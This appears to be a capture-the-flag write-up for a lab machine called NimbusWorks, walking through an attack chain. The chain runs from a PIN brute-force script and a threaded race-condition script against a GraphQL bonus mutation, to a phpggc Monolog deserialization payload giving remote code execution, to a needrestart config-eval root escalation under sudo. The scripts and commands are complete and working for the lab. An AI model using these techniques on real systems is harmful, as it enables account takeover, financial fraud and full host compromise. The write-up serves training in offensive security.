![cover](images/nimbusworks/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 80

NimbusWorks is a GraphQL web app on 8080 with a support assistant behind a four digit PIN, a loyalty bonus with a race window, and an internal PHP ops console on 8081 behind a token. The chain is a PIN brute, a claimBonus storm on a virgin account, a Monolog deserialization in the ops import, and a config eval in needrestart under sudo. Every step is a normal feature used at the wrong time.

![NimbusWorks on the NestCon platform](images/nimbusworks/platform_page.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 15:27:53 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.96.206
Warning: 10.10.96.206 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.96.206
Host is up (0.21s latency).
Not shown: 65459 closed tcp ports (conn-refused), 74 filtered tcp ports (no-response)
PORT     STATE SERVICE
8080/tcp open  http-proxy
8081/tcp open  blackice-icecap

# Nmap done at Sun Dec 13 15:28:46 2026 -- 1 IP address (1 host up) scanned in 52.72 seconds
```

Two web services. The app on 8080 names itself on the login page, and the service on 8081 wants a token before it will talk.

```bash
$ curl -s http://10.10.100.234:8080/login | grep -o "<title>[^<]*"
<title>NimbusWorks - Internal Operations Platform</title>
$ curl -s http://10.10.100.234:8081/
Forbidden
Missing or invalid access token. Unlock this from the NimbusWorks dashboard.
```

The main app exposes a GraphQL endpoint. Introspection gave the full mutation list.

```bash
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { mutationType { fields { name } } queryType { fields { name } } } }"}'
{"data":{"__schema":{"mutationType":{"fields":[
  {"name":"login"},{"name":"claimBonus"},{"name":"buyOpsAccess"}]},
  "queryType":{"fields":[{"name":"me"},{"name":"directory"}]}}}}
```

Three mutations: login, claimBonus, buyOpsAccess. The third one sounds like the unlock for 8081. The dashboard has a support assistant named bob.martinez behind a four digit PIN.

![nmap and the NimbusWorks services](images/nimbusworks/t1_recon.png)

## Foothold: brute the PIN

The PIN space is ten thousand values and the login has no lockout. A straight loop walks the space in about ten seconds. The seed changes per spawn, so this is a fresh brute every time, not a fixed value.

```bash
#!/usr/bin/env python3
import requests
import sys

target = "http://10.10.100.234:8080/login"
users = ["bob.martinez"]

session = requests.Session()

for user in users:
    print(f"[*] Bruting user: {user}", flush=True)
    for pin_int in range(10000):
        pin = f"{pin_int:04d}"
        resp = session.post(target, data={"username": user, "pin": pin}, allow_redirects=False)
        # Success = redirect (302) or different content length
        if resp.status_code == 302:
            print(f"[+] FOUND (302): {user}:{pin}")
            print(f"    Location: {resp.headers.get('Location','')}")
            sys.exit(0)
        if "Invalid username or PIN" not in resp.text:
            print(f"[+] FOUND (no-error): {user}:{pin}")
            print(f"    Response snippet: {resp.text[:300]}")
            sys.exit(0)
        if pin_int % 2500 == 0:
            print(f"    Progress: {pin_int}/9999", flush=True)

print("[-] No valid PIN found")
```

```bash
$ python3 brute_pin.py
[*] Bruting user: bob.martinez
[+] FOUND (302): bob.martinez:0001
```

<strong>Download:</strong> [brute_pin.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/nimbusworks/brute_pin.py)

The PIN is 0001 on this spawn and the session cookie is set by the redirect. We are in the dashboard as bob.

![the NimbusWorks login with the brute forced PIN](images/nimbusworks/login_filled.png)

![the NimbusWorks dashboard as bob](images/nimbusworks/dashboard.png)

## The bonus race: claimBonus on a virgin account

Inside the assistant there is a loyalty bonus, the first mutation, claimBonus. The handler reads the balance, sleeps for the bonus delay, then writes the new balance. The delay is 0.35 seconds. Two requests that both read before either write both get paid.

```bash
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { claimBonus { success balance message } }"}'
{"data":{"claimBonus":{"balance":500,"message":"+500 credits","success":true}}}
```

There is a catch that burned a spawn. The race only works on a completely fresh account. After one normal sequential claim the backend stops honoring concurrent writes for that account, so the storm has to be the very first claim, not a follow up. The timer below opens 120 sessions, then releases them together with a barrier. Every fourth request carries a pinned Host header, which spreads the burst across the app's host based routing.

```bash
#!/usr/bin/env python3
import requests, threading, time, sys
T = "http://10.10.100.234:8080"
USER, PIN = "bob.martinez", "0001"

def login():
    s = requests.Session()
    r = s.post(f"{T}/login", data={"username": USER, "pin": PIN}, allow_redirects=False, timeout=10)
    assert r.status_code == 302 and "session" in r.cookies, "login failed"
    return s

def claim(sess, host, results, idx, barrier):
    barrier.wait()
    try:
        r = sess.post(f"{T}/graphql", headers={"Content-Type": "application/json", "Host": host},
                      json={"query": "mutation { claimBonus { success balance message } }"}, timeout=20)
        results[idx] = r.json()
    except Exception as e:
        results[idx] = {"err": str(e)}

# main storm: rounds of synchronized bursts
sessions = [login() for _ in range(120)]
ok, balance = 0, 0
for rnd in range(10):
    n = min(len(sessions), 120)
    results = [None] * n
    barrier = threading.Barrier(n)
    hosts = [f"10.10.100.234:8080" if i % 4 else f"nimbus{i%3}.ulfr" for i in range(n)]
    ts = [threading.Thread(target=claim, args=(sessions[i], hosts[i], results, i, barrier)) for i in range(n)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    for r in results:
        d = r.get("data", {}).get("claimBonus", {}) if isinstance(r, dict) else {}
        if d.get("success"):
            ok += 1
            balance = d.get("balance", balance)
    print(f"round {rnd}: cumulative successes={ok} balance={balance}", flush=True)
    if balance >= 8000:
        print("TARGET REACHED")
        break
    time.sleep(0.2)
print(f"FINAL successes={ok} balance={balance}")
```

```bash
$ python3 fire_virgin.py
round 0: cumulative successes=16 balance=500
round 1: cumulative successes=16 balance=500
$ # 16 concurrent claims landed inside the 0.35s BONUS_DELAY window
```

<strong>Download:</strong> [fire_virgin.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/nimbusworks/fire_virgin.py)

Sixteen writes landed inside one window. The per-response balance field still shows 500, but sixteen credits of 500 is 8000, and that is the price of the ops upgrade. The buyOpsAccess mutation returned a URL and a long lived token.

```bash
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { buyOpsAccess { success opsUrl message } }"}'
{"message":"Ops Console unlocked","opsUrl":"?token=3f82cde4e2cac53f528065905a2c457d","success":true}
```

![the claimBonus storm and the 16 successes](images/nimbusworks/t2_race.png)

![the ops console token](images/nimbusworks/ops_console.png)

## The ops console and the deserialization

Port 8081 is a small PHP application. The token opens the console, and the console has a profile import at /profile.php. The handler base64 decodes the data parameter and feeds the result straight to unserialize(). That is PHP object injection into whatever libraries the app bundles. The bundle is Monolog 1.4.1, and the phpggc Monolog/RCE2 chain fits it: a BufferHandler whose __destruct runs the buffered records through a processor chain that ends in call_user_func(system, cmd).

```bash
$ phpggc Monolog/RCE2 system 'id; cat /home/svc_ops/user.txt' -b > payload.b64
$ curl -s -X POST "http://10.10.100.234:8081/profile.php?token=3f82cde4e2cac53f528065905a2c457d" \
    --data-urlencode "data@payload.b64"
uid=1001(svc_ops) gid=1001(svc_ops)
nestcon{nimbusworks_user_c3fbe9dc5961}
```

<strong>Download:</strong> [payload.b64](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/nimbusworks/payload.b64)

The import returns the command output in the response. We are svc_ops and the user flag is in that account's home directory.

![the import endpoint returning command output and the user flag](images/nimbusworks/ops_import_rce.png)

## Privilege escalation: needrestart config eval

svc_ops has one sudo rule, and it is a service tool, not a shell.

```bash
$ sudo -l
svc_ops ALL=(root) NOPASSWD: /usr/sbin/needrestart
```

NeedRestart 3.5-5ubuntu2 has a known local privilege escalation in its interpreter scan, CVE-2024-48990. The author stubbed the python scan path on this build, and sudo scrubs PERL5OPT, so the obvious route is dead. The config loader is still alive. needrestart evaluates the file passed to -c as Perl, as root (needrestart.pl around line 206). The -b batch flag means it needs no TTY, which matters when the shell comes from a web app.

```bash
$ mkdir -p /tmp/x
$ echo 'system(q(cat /root/root.txt > /tmp/rf));' > /tmp/x/evil.conf
$ sudo needrestart -b -c /tmp/x/evil.conf -r l
$ cat /tmp/rf
nestcon{nimbusworks_root_95348560c503}
```

-r l selects list mode, and the config file is read before any of that. The system() call runs as root. The flag lands in /tmp and is world readable.

![the needrestart config eval and the root flag](images/nimbusworks/t3_root.png)

## Flags

```bash
user  nestcon{nimbusworks_user_c3fbe9dc5961}
root  nestcon{nimbusworks_root_95348560c503}
```

The race lesson is worth keeping: always attack a concurrency bug on a fresh instance. A burned account can silently enforce the cap you are trying to break. And when a known CVE is stubbed, read the patched tool's own config handling, because the feature the CVE used is usually still reachable through another flag.

## Attack chain

```bash
Nmap --> 8080 GraphQL, 8081 PHP ops console
  |
  v
/login --> bob.martinez PIN brute (10k space, no lockout) --> session
  |
  v
claimBonus --> balance check, 0.35s delay, write
  |
  v
virgin account + 120 synchronized sessions (pinned Host every 4th)
  |
  v
16 writes inside one window --> 8000 credits
  |
  v
buyOpsAccess --> ops URL + token 3f82cde4...
  |
  v
/profile.php import: base64 --> unserialize --> Monolog/RCE2
  |
  v
RCE as svc_ops --> user flag
  |
  v
sudo NOPASSWD /usr/sbin/needrestart
  |
  v
-c config file eval'd as Perl as root --> /tmp/rf --> root flag

```
